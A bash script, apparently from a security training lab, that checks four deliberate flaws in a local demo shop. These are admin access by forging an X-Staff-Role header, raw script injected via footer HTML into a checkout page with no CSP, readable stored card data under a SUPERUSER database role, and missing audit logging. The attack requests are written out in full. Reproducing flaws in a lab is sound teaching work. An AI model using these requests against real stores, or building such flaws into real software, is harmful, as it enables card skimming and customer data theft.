#!/usr/bin/env bash
# main ブランチ（脆弱性のある構成）で、4つの構造上の問題が再現することを確かめる。
# 1件でも期待どおりでなければ終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24180}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-lab-d177-shop"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")==sys.argv[1] else 1)' "$SERVICE_ID" 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d lab_shop -t -A -c "SELECT count(*) FROM admin_audit_logs;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read admin_audit_logs count (got '${pre_logs}')" >&2
  exit 1
fi

echo "=== [1] Admin privilege: a forged X-Staff-Role header is accepted without login ==="
curl -fsS -m 5 -H "X-Staff-Role: admin" "${BASE_URL}/admin/api/customers" > "$TMP_DIR/customers.json"
python3 - "$TMP_DIR/customers.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
rows = d.get("customers") or []
names = [r.get("full_name") for r in rows]
if d.get("count") != 3 or names != ["山田 太郎", "佐藤 花子", "鈴木 一郎"]:
    sys.exit(f"FAIL: expected forged header to read 3 customers, got {names}")
if not all(r.get("email", "").endswith("@example.invalid") and r.get("phone", "").startswith("090-0000-") for r in rows):
    sys.exit("FAIL: expected customer email/phone in forged-header response")
print(f"REPRODUCED [1]: forged header read {len(rows)} customers incl. name/email/phone/address without any login.")
PY

echo "=== [2] Checkout page: admin-editable HTML is injected into the payment page, no CSP ==="
marker="lab-skim-$(date +%s)-$RANDOM"
payload="<script data-lab-marker=\"${marker}\">/* lab marker: a real attacker could read #card-number here */</script>"
body="$(python3 -c 'import json,sys; print(json.dumps({"value": sys.argv[1]}))' "$payload")"
curl -fsS -m 5 -X PUT -H "X-Staff-Role: admin" -H "Content-Type: application/json" \
  --data "$body" "${BASE_URL}/admin/api/settings/footer_html" > "$TMP_DIR/put.json"
curl -fsS -m 5 -D "$TMP_DIR/checkout_hdr.txt" "${BASE_URL}/checkout" > "$TMP_DIR/checkout.html"
python3 - "$TMP_DIR/checkout_hdr.txt" "$TMP_DIR/checkout.html" "$marker" <<'PY'
import pathlib, sys
hdr = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8").lower()
page = pathlib.Path(sys.argv[2]).read_text(encoding="utf-8")
marker = sys.argv[3]
if "カード番号" not in page or 'id="card-form"' not in page:
    sys.exit("FAIL: checkout page does not render the card form")
if f'<script data-lab-marker="{marker}">' not in page:
    sys.exit("FAIL: expected injected <script> to appear raw on the checkout page")
if "content-security-policy:" in hdr:
    sys.exit("FAIL: expected no Content-Security-Policy header on vulnerable main")
print("REPRODUCED [2]: injected <script> is served raw on /checkout next to the card form, and no CSP header is sent.")
PY

echo "=== [3] Privilege: admin console can read the stored card table; DB role is SUPERUSER ==="
curl -fsS -m 5 -H "X-Staff-Role: admin" "${BASE_URL}/admin/api/cards" > "$TMP_DIR/cards.json"
python3 - "$TMP_DIR/cards.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
last4 = sorted(r.get("last4") for r in d.get("cards") or [])
if last4 != ["7101", "7102", "7103"]:
    sys.exit(f"FAIL: expected stored last4 values via admin console, got {last4}")
print("REPRODUCED [3a]: forged admin read brand/last4/expiry of all 3 stored cards.")
PY
is_super="$(docker compose exec -T api python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
if [[ "$is_super" != "True" ]]; then
  echo "FAIL: expected app DB role to be SUPERUSER on vulnerable main, got '${is_super}'" >&2
  exit 1
fi
echo "REPRODUCED [3b]: app DB role lab_app is SUPERUSER."

echo "=== [4] Audit trail: none of the admin operations above was recorded ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_shop -t -A -c "SELECT count(*) FROM admin_audit_logs;")"
if [[ "$post_logs" != "$pre_logs" ]]; then
  echo "FAIL: expected no new audit rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED [4]: admin_audit_logs gained 0 rows (pre=${pre_logs}, post=${post_logs})."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
